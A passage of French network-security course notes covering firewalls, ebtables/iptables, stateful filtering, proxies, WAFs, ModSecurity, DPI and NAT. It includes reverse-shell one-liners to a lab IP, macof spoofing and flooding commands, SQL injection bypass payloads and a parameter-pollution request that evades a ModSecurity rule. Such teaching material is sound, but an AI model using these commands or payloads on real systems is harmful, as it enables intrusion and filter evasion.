# --------------------------------S2L1------------------------------------

# Surface d'attaque

L'ensemble des communications réalisables par un attaquant au travers du périmètre de sécurité.

# Le périmètre de sécurité

C'est la frontière (la barrière) entre ce qui est protégé (votre réseau interne) et ce qui ne l'est pas (Internet).

_Le pare-feu (`firewall`) est le gardien de ce périmètre._

# Modèle de filtrage

Le **modèle négatif** fonctionne comme une liste noire : tout est autorisé par défaut, sauf ce qui est explicitement interdit (les menaces connues).

- `Avantage` : rien ne bloque pour les utilisateurs légitimes.
- `Inconvénient` : la surface d'attaque est grande, car une nouvelle menace inconnue passera à travers.

Le **modèle positif** fonctionne comme une liste blanche : tout est interdit par défaut, sauf ce qui est explicitement autorisé (le trafic de confiance).

- `Avantage` : très sécurisé, les nouvelles attaques échouent car elles ne sont pas sur la liste.
- `Inconvénient` : plus lourd à gérer, car cela peut bloquer des communications légitimes si on oublie de les autoriser.

**En résumé :**

- Modèle négatif = autoriser tout, sauf le « mauvais ».
- Modèle positif = bloquer tout, sauf le « bon ».

# Règles : en général, évaluées de haut en bas

Mais l'ordre des règles ne change rien quand elles sont **totalement indépendantes**, c'est-à-dire qu'elles ne se chevauchent jamais.
Pour que l'ordre n'ait aucun impact, il faut que les **critères soient exclusifs**, c'est-à-dire que chaque règle doit viser un élément strictement différent.

_Pour qu'il y ait exclusivité, il faut qu'au moins une colonne rende la combinaison strictement impossible._

## Astuce

**Question** :

> « Existe-t-il un seul paquet réseau qui pourrait correspondre aux deux règles en même temps ? »

- Si la réponse est `Non`, les règles sont exclusives (l'ordre ne change rien).
- Si la réponse est `Oui`, elles se chevauchent (l'ordre est hyper important).

## Exemple

- Impossible : un paquet ne peut pas être `TCP` et `UDP` en même temps (exclusif).
- Impossible : un paquet ne peut pas venir de Chine et de France en même temps (exclusif).
- Possible : un paquet peut être `TCP` et correspondre à une case « Tous les protocoles » (non exclusif).

---

# ----------------------------------- TP1 --------------------------------

# Logique

- `NON (A OU B)` est strictement équivalent à `(NON A) ET (NON B)`.
- `NON (A ET B)` est strictement équivalent à `(NON A) OU (NON B)`.

# Rules and Ping

Avant de faire un `ping`, une machine envoie toujours une trame de **diffusion (`broadcast`)** pour trouver l'adresse `MAC` de sa cible.

Si les règles n'autorisent pas le passage d'adresses de `multicast`, le `ping` ne réussira pas, et ce même si l'adresse `IP` ou `MAC` de destination ou source est autorisée... car le `ping` est précédé d'une `ARP request`.

---

# ------------------------------------------------------L2 -----------------------------------

1. La table `MAC` (`MAC Address Table`)
   `MAC --- Port`
2. La table `ARP` (`ARP Table`)
   `MAC ---- IP`
3. La table de liaison de sécurité (`IP Source Binding Table`)
   `MAC ---- IP ----- Port`

# L'ARP Spoofing (ou empoisonnement ARP)

Cible directement la table `ARP` (qui associe les adresses `IP` aux adresses `MAC`) des machines connectées, comme l'ordinateur de la victime ou le routeur.

Le pirate envoie de faux messages `ARP` pour mentir et dire :

> « L'IP du routeur, c'est ma propre adresse MAC. »

La victime met alors à jour sa table `ARP` avec cette fausse information et envoie tout son trafic au pirate au lieu du vrai routeur.

# Mac spoofing

Un attaquant envoie une trame avec une `MAC` usurpée... le switch associe désormais le port derrière lequel se trouve cette dernière à cette adresse `MAC`.

Pour empêcher l'usurpation d'adresse `MAC` (`MAC Spoofing`) sans cryptographie, on doit obligatoirement lier l'adresse `MAC` à son interface physique de réception (le port du commutateur sur lequel la vraie machine est branchée).

# Filtrage de niveau 2

Au travers d'un filtre de niveau liaison, on peut :

**1. Empêcher l'usurpation d'adresses MAC**

C'est le rôle natif d'un commutateur. Il peut lire les adresses `MAC` source et destination contenues dans l'en-tête de niveau 2 et les associer aux ports physiques pour bloquer le `MAC Spoofing`.

**2. Contrôler l'utilisation d'un protocole de niveau 2 (ex. `Spanning Tree`)**

- Le `Spanning Tree` (`STP`) est un protocole qui tourne intégralement dans la couche 2.
- Les messages `STP` voyagent dans des trames Ethernet classiques.
- Comme le filtre est de niveau 2, il sait lire tout ce qui est en couche 2. Il repère l'identifiant du `Spanning Tree` dans la trame et peut dire :

> « Toi, tu es du Spanning Tree, je t'interdis de passer sur ce port. »

**3. Contrôler l'utilisation d'un protocole de niveau 3 (ex. `IPv4`, `IPv6`, `ARP`)**

- L'`IPv4`, l'`IPv6` et l'`ARP` sont des protocoles de niveau 3 (Réseau). Ils sont encapsulés (cachés) à l'intérieur de la trame de niveau 2.
- L'astuce : dans chaque trame de niveau 2, il y a une étiquette obligatoire appelée `EtherType`. Cette étiquette sert à annoncer ce qui est caché à l'intérieur.
  - Si la trame transporte de l'`IPv4`, l'étiquette dit `0x0800`.
  - Si elle transporte de l'`ARP`, l'étiquette dit `0x0806`.
- Le filtre de niveau 2 ne lit pas le contenu du paquet `IP`, mais il lit cette étiquette de niveau 2. C'est grâce à elle qu'il peut décider :

> « Je vois l'étiquette ARP, je bloque la trame » ou « Je vois l'étiquette IPv6, j'autorise la trame. »

## Protocole de couche supérieure

- En couche 2 (Ethernet) : le champ `EtherType` annonce le protocole L3 (`IPv4`, `IPv6`, `ARP`...).
- En couche 3 (IP) : le champ `Protocol` annonce le protocole L4 (`TCP`, `UDP`, `ICMP`...).

---

# ---------------------------TP2------------------------------

# Linux filter

- `ebtables`
- `iptables`

# Options communes

- `-F` : pour vider les règles (`Flush`).
- `-P` : pour définir la politique par défaut (`Policy`).
- `-A` : pour ajouter une règle à la fin (`Append`).
- `-D` : pour supprimer une règle (`Delete`).
- `-L` : pour lister les règles (`List`).

## `ebtables` : filtre les trames Ethernet au niveau 2 (liaison de données) du modèle OSI

Il travaille principalement avec :

- les adresses `MAC` source et destination ;
- les interfaces réseau d'entrée et de sortie ;
- le type de protocole Ethernet (`IPv4`, `ARP`, `IPv6`...).

**Exemple** :

```bash
sudo ebtables -A MAC_CHECK -i eth0 -s 02:42:c0:a8:01:01 -j ACCEPT
```

```
-A MAC_CHECK : ajoute une règle dans la chaîne MAC_CHECK.
-i eth0 : vérifie les trames reçues sur eth0.
-s 02:42:c0:a8:01:01 : vérifie l'adresse MAC source.
-j ACCEPT : autorise la trame si les conditions correspondent.
```

## `iptables` : filtrage au niveau 3 et 4

`iptables` permet de filtrer les paquets `IP` au niveau 3 (réseau) et de prendre en compte certains éléments du niveau 4 (transport).

Il travaille notamment avec :

- les adresses `IP` source et destination ;
- les protocoles `TCP`, `UDP` et `ICMP` ;
- les ports source et destination (`TCP`/`UDP`) ;
- les interfaces réseau.

**Exemple** :

```bash
sudo iptables -A INPUT -p tcp --dport 80 -j ACCEPT
```

```
-A INPUT : ajoute une règle pour les paquets destinés à la machine.
-p tcp : concerne le protocole TCP.
--dport 80 : concerne le port de destination 80 (HTTP).
-j ACCEPT : autorise le paquet.
```

# Ebtables

## Chaîne

Une chaîne est simplement une liste de règles de filtrage réseau. Chaque règle indique :

- une condition à vérifier ;
- une action à effectuer si cette condition est respectée.

## 3 chaînes standards

Elles sont prédéfinies et associées à des situations différentes :

- `INPUT` = trafic entrant destiné à la machine ;
- `OUTPUT` = trafic sortant généré par la machine ;
- `FORWARD` = trafic qui traverse la machine.

**Exemples** :

```bash
sudo ebtables -A FORWARD -j MAC_CHECK
sudo ebtables -A INPUT -j MAC_CHECK
```

Elles signifient :

- dans la chaîne `FORWARD`, appeler la chaîne `MAC_CHECK` pour vérifier les trames qui traversent le switch ;
- dans `INPUT`, appeler `MAC_CHECK` pour vérifier les trames destinées au switch.

**Pourquoi ne pas mettre directement les règles dans `INPUT` et `FORWARD` ?**

Réponse : pour ne pas recopier les mêmes règles deux fois.

# Mac spoofing

```bash
sudo macof -n 2 -e 02:42:c0:a8:05:01
```

- `macof` : génère du trafic Ethernet avec des adresses `MAC` usurpées.
- `-n 2` : génère 2 trames.
- `-e` : définit l'adresse `MAC` source utilisée.

## Mac flooding

**Rules**

- Si la même adresse `MAC` est reçue sur un autre port, le switch fait la mise à jour de l'association.
- Si une nouvelle adresse `MAC` arrive sur le même port, le switch crée une nouvelle entrée (donc pas de mise à jour).

Ainsi :

> `sudo macof -n 1000` crée une inondation `MAC`.

---

# -------------------------L3---------------------------

- `Ports 0 à 1023 (Privilégiés)` : seul `root` peut ouvrir une application qui écoute (mode serveur) sur ces ports.
- `Ports 1024 à 65535 (Non-privilégiés)` : tout le monde peut y ouvrir une application en écoute.
- `Trafic sortant (Mode Client)` : tout le monde peut se connecter à n'importe quel port distant (0-65535), car le système attribue automatiquement au client un port local supérieur à 1024 (port éphémère).

## Codes ICMP

- `Code 0 - Network Unreachable` : le routeur ne sait pas par quel chemin passer.
- `Code 1 - Host Unreachable` : le routeur connaît le réseau, mais la machine de destination finale ne répond pas.
- `Code 3 - Port Unreachable` : le paquet est bien arrivé à la machine de destination, mais aucun programme n'est en écoute sur le port demandé.
- `Code 13 - Communication Administratively Prohibited` : le paquet a été bloqué volontairement en chemin par un pare-feu (`Firewall`) ou une liste de contrôle d'accès (`ACL`).

# Stateful Mode

Le filtrage à état est une technologie de pare-feu qui n'analyse pas les paquets de manière isolée, mais garde en mémoire l'historique complet de la conversation.

Imaginez un vigile à l'entrée d'un bâtiment :

- `Mode classique (Stateless)` : le vigile vérifie son registre à chaque fois que quelqu'un passe la porte, même s'il vient de le voir sortir il y a deux secondes.
- `Mode à état (Stateful)` : dès que vous sortez, le vigile note votre nom sur un post-it (« Session active »). Quand vous revenez avec votre badge, il se rappelle de vous et vous laisse rentrer instantanément sans tout revérifier.

**Les 4 états clés du tableau, expliqués simplement :**

1. `NEW` (Nouveau) : c'est le tout premier paquet qui demande à ouvrir une discussion. Le pare-feu vérifie minutieusement ses règles pour savoir s'il l'autorise ou non.

2. `ESTABLISHED` (Établi) : la discussion a été acceptée. Tous les paquets qui suivent (les réponses du serveur, l'échange de données) font partie de cette conversation. Le pare-feu les laisse passer les yeux fermés, car il a mémorisé la connexion.

3. `RELATED` (Lié / Associé) : c'est un paquet qui commence une nouvelle discussion, mais qui est directement lié à une discussion déjà existante.
   - Exemple concret : vous téléchargez un fichier en `FTP`. Le canal de commande (`ESTABLISHED`) demande l'ouverture d'un deuxième canal pour transférer le fichier. Le pare-feu comprend le lien et l'autorise automatiquement. C'est aussi ici que passent les messages d'erreur `ICMP` (comme le fameux `Code 13`) générés à cause d'une connexion existante.

4. `INVALID` (Invalide) : c'est un paquet anormal, mal formé, ou qui prétend faire partie d'une conversation qui n'a jamais existé. Le pare-feu le jette immédiatement à la poubelle par sécurité.

**Le mode Stateful améliore la sécurité de trois manières majeures :**

**1. Il bloque les attaques par « faux paquets de retour » (falsification)**

- En mode `Stateless` (classique) : pour que vous puissiez recevoir les réponses d'Internet, le pare-feu est obligé de laisser ouverts tous les ports supérieurs à 1024 en entrée. Un pirate peut en profiter : il lui suffit de fabriquer un paquet malveillant et de cocher la case « Réponse » (flag `TCP ACK`). Le pare-feu `Stateless` se fait berner et le laisse entrer.
- En mode `Stateful` : si un pirate envoie un paquet en prétendant « Je suis la réponse du serveur web », le pare-feu vérifie ses post-it (sa table d'états). S'il ne trouve aucune trace d'une requête `NEW` envoyée par vous, il comprend immédiatement que c'est une attaque. Le paquet est classé en `INVALID` et jeté à la poubelle.

**2. Fermeture totale des ports par défaut**

Avec le mode `Stateful`, la règle d'entrée est drastique : on bloque 100 % des connexions entrantes.
Le pare-feu n'ouvre une micro-autorisation temporaire pour un paquet de retour (`ESTABLISHED`) que pendant la fraction de seconde où vous attendez activement une réponse. Dès que la discussion est finie, le post-it est arraché et la porte se referme. Les pirates qui scannent votre IP de l'extérieur ne voient aucun port ouvert.

## Un problème

Le filtrage à état classique inspecte uniquement les en-têtes des paquets (couche 3 et couche 4 : adresses `IP` et ports) pour suivre les connexions.
Cependant, certains protocoles complexes (comme `FTP`, `SIP` pour la téléphonie, ou `H.323`) écrivent des informations de routage (comme un nouveau numéro de port à ouvrir) à l'intérieur même des données utiles du paquet (couche 7 - Application).

- Comme ces informations sont cachées dans les données, le pare-feu à état standard ne les voit pas. Il est alors incapable d'anticiper l'ouverture de la connexion annexe et finit par la bloquer.
- La solution obligatoire : pour corriger ce défaut, le pare-feu doit utiliser des modules d'aide spécifiques (appelés `Application Layer Gateways` ou connexions `RELATED`).

---

# -----------------------TP2 ----------------------------------

# Le principe de l'anti-spoofing

Un paquet usurpe une adresse quand il porte une adresse source qui ne correspond pas à l'endroit d'où il arrive. L'attaquant ne contrôle pas la topologie du réseau, mais il contrôle l'adresse source qu'il écrit. Le firewall doit donc vérifier que l'adresse source est cohérente avec l'interface d'arrivée.

# Commandes

- `nc -zv 10.10.0.1 80` : teste la connexion sur l'IP et le port indiqués.
- `nc -l -p [-n] 8080` : met un port en écoute, en attente de connexion entrante ; le `-n` empêche la résolution DNS.

## Redirection

- `bash -i >& /dev/tcp/10.6.6.6/8080 0>&1` : redirige le shell vers l'IP et le port indiqués.
- `nc 10.6.6.6 8080 -e /bin/bash`

# FTP

## Le concept de base : les deux connexions

Quand vous naviguez sur le Web (`HTTP`), tout passe par un seul tube : vous demandez une page, elle arrive dans le même tube.

En `FTP`, c'est différent, il y a **deux connexions distinctes** :

1. `La connexion de contrôle (ftp-ctrl, port 21 du serveur)` :

C'est une connexion pour l'échange des commandes. Quand vous tapez votre mot de passe, ou quand vous tapez des commandes comme `dir` (lister les fichiers) ou `bye` (quitter), les messages passent par ce tube. Elle reste ouverte tout au long de la session.

2. `La connexion de données (ftp-data, port 20 du serveur)` :

C'est un tube temporaire qui ne s'ouvre que lorsqu'il y a un transfert de contenu (par exemple, pour afficher le résultat de la commande `dir`, ou pour télécharger/envoyer un fichier). Dès que le transfert est fini, ce tube se ferme.

## A. Le Mode Standard (ou Mode Actif) : le monde à l'envers

1. `Contrôle` : Alice se connecte au serveur `FTP` sur le port 21. C'est un flux classique de l'interne vers l'externe. Le pare-feu accepte.

2. `Préparation des données` : Alice tape `dir`. Pour envoyer la liste des fichiers, il faut ouvrir le deuxième tube (données). Alice choisit un port au hasard sur sa machine (par exemple, le port 5001) et dit au serveur via le tube de contrôle :

> « Hé, je t'attends sur mon port 5001 ! »

3. `Le problème de sécurité` : pour envoyer les données, c'est le serveur `FTP` qui initie la connexion depuis son port 20 vers le port 5001 d'Alice.

**Pourquoi c'est un problème pour le pare-feu ?**

Le paquet de données arrive de l'Internet (`IN EXT`) vers le réseau interne. Dans un réseau sécurisé, le pare-feu bloque par défaut toutes les connexions initiées par l'extérieur. Si on veut que le `FTP` standard marche, on est obligé d'ouvrir tous les ports supérieurs à 1024 du réseau interne aux connexions venant du port source 20. Un pirate externe n'a qu'à modifier son port source pour qu'il devienne 20 afin de scanner ou attaquer n'importe quel port d'Alice ou de Bob.

## B. Le Mode Passif : le client garde le contrôle

1. `Contrôle` : le client tape la commande passive dans son terminal.

2. `Préparation des données` : le client tape `dir`. Cette fois, il envoie la commande `PASV` au serveur pour lui dire :

> « Je suis derrière un pare-feu, passe en mode passif. »

3. `La réponse du serveur` : le serveur `FTP` ouvre un port aléatoire (supérieur à 1024) sur sa propre machine (par exemple 8432) et répond au client :

> « D'accord, connecte-toi sur mon port 8432 pour récupérer tes données. »

4. `La connexion` : c'est le client (Alice ou Bob) qui initie la connexion de données de l'intérieur vers l'extérieur (`IN INT`), depuis un port aléatoire vers le port 8432 du serveur.

**Pourquoi c'est mieux pour votre réseau interne ?**

C'est le client qui initie les deux connexions (contrôle et données) de l'intérieur vers l'extérieur. Le pare-feu n'a jamais besoin d'autoriser une connexion initiée par Internet vers le LAN.

### Module `nf_conntrack_ftp`

**1. Sans le module `nf_conntrack_ftp`**

- Alice (`192.168.0.1`) veut se connecter au serveur `FTP` (`10.9.9.9`).
- Elle établit une connexion de contrôle :

`Alice:1025  ──────────>  FTP:21`

- Ensuite, pour transférer des données, le serveur `FTP` doit initier une deuxième connexion vers Alice :

`FTP:20  ──────────>  Alice:1026`

**Le problème** :

- le firewall voit une nouvelle connexion entrante depuis Internet vers le réseau interne ;
- il ne sait pas si cette connexion est légitime. Il faudrait donc autoriser trop largement les connexions entrantes pour que `FTP` fonctionne.

**2. Avec `nf_conntrack_ftp`**

Cette fois, le module surveille la connexion `FTP`.

- Alice ouvre une connexion vers le port 21 du serveur.
- Le module analyse les commandes `FTP` échangées.
- Il découvre que le serveur doit établir une connexion de données vers Alice sur le port 1026.
- Netfilter crée une autorisation dynamique pour cette connexion.

**Firewall**

- Autorisation dynamique

```
Alice : 192.168.0.1
Port destination : 1026
```

- Connexion `FTP-data` autorisée.
- Cette autorisation concerne uniquement la connexion identifiée comme liée à la session `FTP`.

**3. Pourquoi temporaire ?**

- Parce que cette autorisation n'est pas permanente.
- Pendant le transfert, la connexion est autorisée.
- Lorsque la connexion se termine et que son état expire, l'autorisation disparaît.

Un autre ordinateur sur Internet ne peut donc pas réutiliser librement cette autorisation pour accéder à Alice.

**En bref,** le module `nf_conntrack_ftp` permet à Netfilter d'analyser les échanges `FTP`.

Il surveille notamment les commandes :

- `PORT` : pour le mode standard (actif) ;
- `PASV` : pour le mode passif.

Grâce à cette inspection, Netfilter connaît les ports utilisés pour le transfert de données et crée automatiquement une autorisation dynamique pour la connexion `FTP-DATA`.

`RELATED` = connexion associée à une connexion existante (ex. `FTP-data`).

C'est pour cela qu'on utilise cette règle :

```bash
iptables -A FORWARD -m state --state ESTABLISHED,RELATED -j ACCEPT
```

## Commandes

- `sudo modprobe nf_conntrack_ftp` : permet à Netfilter d'analyser les commandes `FTP` et de reconnaître les connexions `FTP-DATA`.
- `conntrack -L` : permet d'afficher la liste des connexions suivies par Netfilter :
  - `NEW` : nouvelle connexion ;
  - `ESTABLISHED` : connexion établie ;
  - `RELATED` : connexion associée à une connexion existante ;
  - `TIME_WAIT` : connexion `TCP` en cours de fermeture.
- `-m conntrack --ctstate NEW,ESTABLISHED` : utilise le suivi de connexion pour n'autoriser que les nouvelles connexions (`NEW`) et les connexions déjà établies (`ESTABLISHED`).

---

# ---------------------------L4 - Proxy-----------------------------------

# Proxy

- Surveiller les communications.
- Analyser les demandes.
- Bloquer les accès dangereux ou interdits.
- Avoir une meilleure visibilité sur les échanges (_par exemple, il peut savoir qu'un utilisateur essaie d'accéder à Facebook ou de télécharger un fichier_).

# Rôles

- Le proxy joue un rôle d'intermédiaire.
- Le proxy joue le rôle de client vis-à-vis du serveur.
- Le proxy joue le rôle de serveur vis-à-vis du client.

Un intermédiaire de :

- `niveau réseau` est tout simplement un `routeur` ;
- `niveau liaison` est un `commutateur`.

On trouve ainsi des proxys de niveau :

- `Circuit` : il travaille principalement au niveau de la couche 5 (Session) du modèle OSI. Il gère l'établissement et le suivi des connexions entre deux machines. Certains mécanismes interviennent aussi aux couches inférieures.
- `Application` : il travaille à la couche 7 (Application). Il comprend les protocoles applicatifs comme `HTTP`, `FTP`, `SMTP`, etc.

# Types

- `Forward proxy` : protégeant un client (en aval)
  `Client ──► [Forward proxy] ──► Internet / serveurs`

- `Reverse proxy` : protégeant un serveur (en amont)
  `Internet / clients ──► [Reverse proxy] ──► Serveur`

_En amont d'un élément = avant lui sur ce trajet, et en aval d'un élément = après lui sur ce trajet._

# WAF

C'est un pare-feu applicatif (couche 7 OSI) qui analyse le trafic `HTTP`/`HTTPS` afin de détecter et bloquer les attaques visant les applications et serveurs web.

## À quoi ça sert ?

- Imagine que tu possèdes un site web avec une page de connexion.
- Un pirate essaie d'envoyer une requête malveillante pour accéder à ta base de données.
- Le `WAF` va analyser les requêtes `HTTP`/`HTTPS` qui arrivent sur ton site et essayer de détecter les attaques.
- S'il détecte une requête dangereuse, il peut la bloquer.

## Différence entre Firewall classique et WAF

**Firewall classique**
- Protège le réseau.
- Analyse `IP`, ports, protocoles.
- Filtre les connexions.

**WAF**
- Protège les applications web.
- Analyse les requêtes `HTTP`.
- Détecte les attaques web.

> En bref, le Firewall protège le réseau, le WAF protège le site web.

## Stratégies de détection

### `Modèle positif` : on n'autorise que ce qui est attendu

- Conformité au protocole `HTTP`.
- Conformité à l'application `HTTP` : les requêtes doivent suivre le format attendu par le serveur.
- Les règles peuvent prendre la forme de signatures, de règles ou de code, et certains outils les génèrent en partie automatiquement en observant le trafic légitime.

### `Modèle négatif` : on bloque ce qui est connu comme dangereux

- Bases d'adresses `IP` d'équipements compromis.
- Signatures/règles décrivant le trafic d'attaque, par exemple une regex bloquant les requêtes contenant des commandes comme `telnet` ou `ftp`.
- Score d'anomalie : chaque règle attribue une note, les notes se cumulent, et le trafic n'est bloqué que si un seuil est dépassé. Cela limite les faux positifs.
- Approche proche des `IDS`/`IPS` (analyse par signature + comportementale).

## Comment déployer ?

Il existe deux façons de déployer un `WAF` :

- **En reverse proxy** : le `WAF` est un intermédiaire placé devant le serveur web.

  Avantages :
  - Un seul `WAF` peut protéger plusieurs serveurs web.
  - La configuration des règles de sécurité est centralisée.

  Inconvénient :
  - Si le `WAF` tombe en panne et qu'il n'y a pas de système de secours, les utilisateurs risquent de ne plus pouvoir accéder aux sites.

- **En composant du serveur** : le `WAF` est directement installé sur le serveur web pour filtrer les requêtes.

  Avantages :
  - Chaque serveur possède sa propre protection.
  - La panne d'un `WAF` intégré ne bloque pas nécessairement les autres serveurs.

  Inconvénient :
  - Si tu as 10 serveurs, tu dois potentiellement configurer et maintenir 10 `WAF`.

# Normalisation

Elle consiste à transformer les requêtes envoyées au serveur en une forme canonique (`unique et standardisée`) **avant** de les comparer à la politique de filtrage, afin qu'un attaquant ne puisse pas masquer une attaque derrière des variantes de codage ou de syntaxe.

---

# -----------------TP4--------------------

```bash
sudo iptables -R FORWARD 6 -d 198.18.1.4/32 -i eth1 -o eth0 -p tcp -m tcp --dport 80 -m conntrack --ctstate NEW,ESTABLISHED -j ACCEPT
```

- `-R FORWARD 6` : remplace la règle numéro 6 existante dans la chaîne `FORWARD`.
- `-d 198.18.1.4/32` : s'applique uniquement aux paquets destinés à cette adresse IP précise.
- `-i eth1` : interface d'entrée.
- `-o eth0` : interface de sortie.
- `-p tcp` : filtre le protocole `TCP`.
- `-m tcp --dport 80` : charge le module d'extension `TCP` de `iptables`. C'est ce module spécifique qui permet d'utiliser des options avancées propres à `TCP`, comme ici le port de destination (`--dport 80`) ou les drapeaux (flags `SYN`, `ACK`, etc.).
- `-m conntrack --ctstate NEW,ESTABLISHED` : utilise le suivi de connexion pour n'autoriser que les nouvelles connexions (`NEW`) et les connexions déjà établies (`ESTABLISHED`).
- `-j ACCEPT` : (`Jump`) autorise le passage des paquets qui respectent tous ces critères.

# Injection SQL

Le formulaire envoie `EID` et `Password` tels quels dans une requête SQL, sans les nettoyer. Résultat : un attaquant peut écrire du code SQL dans le champ `EID` au lieu d'un simple numéro.

## Normalement :

```sql
WHERE eid='10000' and Password='...'
```

→ il faut connaître le bon `EID` et le bon mot de passe.

## Avec `EID = 99999' or '1`, la clause devient :

```sql
WHERE eid='99999' or '1' and Password='...'
```

## À cause des priorités en SQL (`and` avant `or`), ça se lit :

```sql
WHERE eid='99999' or ('1' and Password='...')
```

`1` est toujours vrai → donc tout ce qui est après le `or` ne compte plus. Il ne reste que :

```sql
WHERE eid='99999'
```

→ on est connecté en tant qu'`EID` 99999 (l'admin), sans connaître son mot de passe.

**NB** : en informatique :

- Si la première partie d'un `OR` est vraie, le système s'arrête là et n'évalue pas le reste.
- Si la 1ʳᵉ partie d'un `ET` est fausse, l'expression devient fausse.

# Variantes

[1]
```sql
99999' or 1=1'
```

[2]
```sql
99999' -- '
```

(`-- ` introduit en SQL un commentaire, ce qui rend la deuxième partie de la clause (`and ...`) inactive.)

# ModSecurity

`ModSecurity` (`https://github.com/SpiderLabs/ModSecurity/wiki`) est un module de filtrage intégrable dans un certain nombre de serveurs web permettant de construire un `WAF`. Il permet, au travers de règles, de filtrer le trafic entre un client web et une application web.

## Pollution des paramètres

```
GET /unsafe_credential.php?EID=10000&EID=99999' or '1&Password=x
```

Selon la façon dont le serveur/l'application traite les paramètres dupliqués (le premier, le dernier, une concaténation...), un attaquant peut parfois faire passer une valeur malveillante en profitant d'une incohérence entre ce que `ModSecurity` inspecte et ce que `PHP` utilise réellement.

**Exemple** :
si `ModSecurity` ne vérifie que la première occurrence de `EID` (qui est propre : `10000`) mais que `PHP`, lui, utilise la dernière (`99999' or '1`), alors la règle `2001` est contournée, alors même qu'elle semblait correcte.

## Nomenclature

- `&ARGS:EID` : le compte (nombre d'occurrences) du paramètre `EID` dans la requête — pas sa valeur.
- `<Location "/unsafe_credential.php"> ... </Location>` : indique que les règles suivantes s'appliquent uniquement aux requêtes visant `/unsafe_credential.php`.

## Transformation

`ModSecurity` possède des fonctions appelées fonctions de transformation afin de traiter ce type de problème. Ces fonctions ne modifient pas le contenu envoyé au serveur ou au client, mais créent une copie des données qui est ensuite utilisée dans les variables pour la comparaison. Le niveau de transformation par défaut dépend du type de variable. Certaines variables sont transformées par un décodage standard avant utilisation.

- `t:none` : désactive les transformations précédentes.
- `t:urlDecode` : décode les caractères encodés dans une URL.
- `t:lowercase` : transforme les lettres en minuscules.
- `t:trim` : supprime les espaces au début et à la fin.
- `t:compressWhiteSpace` : remplace les suites de caractères d'espacement par un seul espace.
- `t:trimRight` : supprime les espaces à droite (fin de chaîne).
- `t:trim` : supprime les espaces au début et à la fin.
- (...)

# Utilisation des règles prédéfinies

L'`OWASP` (`https://coreruleset.org/`) diffuse une base de règles pour contrer les attaques les plus courantes.

Le `CRS` (`Core Rule Set`) est un ensemble de règles de sécurité prédéfinies pour `ModSecurity`, développé par l'`OWASP`.

---

# -----------------L5 - Deep Packet Inspection------------------------

La `DPI` est une technique qui analyse le contenu des paquets réseau pour identifier les protocoles utilisés et détecter les communications suspectes.

# Objectifs des outils DPI

- Détecter des attaques au niveau applicatif (examen direct des données).
- Vérifier la conformité des protocoles applicatifs à leurs règles de fonctionnement.
- Associer une communication à une application — c'est l'usage le plus courant.

## Pourquoi l'association communication ↔ application est devenue complexe

Historiquement basée sur le numéro de port, cette association est mise à mal par :

- le pair-à-pair, qui utilise des ports associés à d'autres protocoles (pour se cacher) ;
- la voix/vidéo sur IP, dont les ports sont négociés dynamiquement ;
- les applications qui encapsulent un protocole dans un autre (ex. un service applicatif transporté au-dessus de `HTTP`).

# Techniques de DPI

1. **Analyse protocolaire légère** : vérifie si les champs du paquet respectent les règles du protocole.
   Exemple : vérifier les flags `DNS` pour distinguer une requête d'une réponse.
2. **Bases d'adresses IP et de noms** : identifie un service à partir de son adresse `IP`.
   Exemple : une IP appartenant à Twitter → trafic potentiellement lié à Twitter.
3. **Pattern matching positif** : recherche des motifs caractéristiques d'un protocole.
   Exemple : présence de `GET` ou `HTTP` → trafic probablement `HTTP`.
4. **Pattern matching négatif** : recherche des éléments inhabituels ou suspects.
   Exemple : caractères anormaux dans une requête `DNS` → possible tunnel `DNS`.
5. **Analyse de la dynamique de communication** : étudie le comportement du trafic (taille des paquets, fréquence, échanges).
   Exemple : petits paquets réguliers → `SSH` interactif probable.
6. **Machine Learning** : utilise des algorithmes pour reconnaître automatiquement les types de trafic.
   Exemple : classifier une communication comme `HTTP` ou `SSH` selon ses caractéristiques.

# Un problème pratique : la latence de détection

Certaines techniques nécessitent plusieurs paquets avant de pouvoir qualifier une communication.

**Exemple** :

- `Politique voulue` : autoriser `POP` pour le réseau `192.168.1.0/24`, bloquer tout le reste par défaut (`DROP`).
- `Problème` : si le protocole `POP` n'est identifié qu'après plusieurs échanges, les premiers paquets (avant identification) sont bloqués par la politique par défaut → la communication ne peut jamais être reconnue comme `POP`, puisqu'elle est coupée avant d'être qualifiée.
- `Solutions possibles` :
  - gestion automatique par l'outil `DPI`, en traitant simultanément des politiques à plusieurs niveaux protocolaires ;
  - adaptation manuelle de la politique de filtrage.

---

# ---------------L6 - NAT --------------------

# Problème 1 : communications initiées de l'extérieur impossibles

Le principe du `NAT` dynamique : l'association (adresse publique, port) n'est créée qu'au moment où le premier paquet part de l'intérieur. Avant ça, cette association n'existe pas.

## Conséquence

- Un équipement externe ne peut jamais connaître à l'avance quelle adresse/port public correspond à quel équipement interne, puisque cette information n'existe pas tant que l'interne n'a pas initié la communication.
- Beaucoup de `NAT` bloquent en plus explicitement les communications venant de l'extérieur qui n'ont pas été précédées d'une communication initiée depuis l'intérieur.

## Qui est touché

- `VoIP`/visioconférence : deux pairs veulent communiquer directement entre eux. Si les deux sont derrière un `NAT`, aucun ne peut initier la connexion vers l'autre, car ni l'un ni l'autre ne connaît l'adresse publique de son interlocuteur à l'avance.
- Pair-à-pair (`P2P`) : même logique, un pair ne peut pas se faire contacter directement par un autre pair externe.

# Problème 2 : adresses transportées au niveau applicatif (cas FTP)

## Le principe du FTP

Contrairement à une connexion classique (une seule connexion `TCP`), `FTP` utilise deux connexions :

- une connexion de contrôle (authentification, commandes) ;
- une connexion de données (transfert du fichier lui-même), ouverte séparément.

## Le problème concret

- Pour ouvrir la connexion de données, le client envoie, dans le contenu applicatif de la connexion de contrôle, une commande `PORT` contenant sa propre adresse `IP` privée et un port : `PORT 192.168.2.1,49051`
- Le `NAT`, lui, ne traduit que les en-têtes `IP`/`TCP` des paquets — il ne touche pas au contenu applicatif.

`Résultat` : le serveur `FTP` externe reçoit l'adresse `192.168.2.1`, qui est une adresse privée, inutilisable depuis l'extérieur. Il tente d'ouvrir la connexion de données vers cette adresse... et échoue, car il n'a aucun moyen d'y accéder.

Donc le transfert de fichier échoue, alors même que la connexion de contrôle, elle, fonctionnait très bien.

# ALG : Application Level Gateway

## Le principe

Une `ALG` est une extension du `NAT`, spécifique à un protocole (ici `FTP`), qui comprend le protocole applicatif et sait modifier son contenu, pas seulement les en-têtes `IP`/`TCP`.

C'est la solution au problème 2 vu ci-dessus (adresses dans le contenu applicatif).

## Déroulement pas à pas

`Contexte` : réseau interne `192.168.2.0/24`, `NAPT` avec adresse externe `198.18.1.254`, ports `10000`–`20000`.

**Étape 1 — Ouverture de la connexion de contrôle**
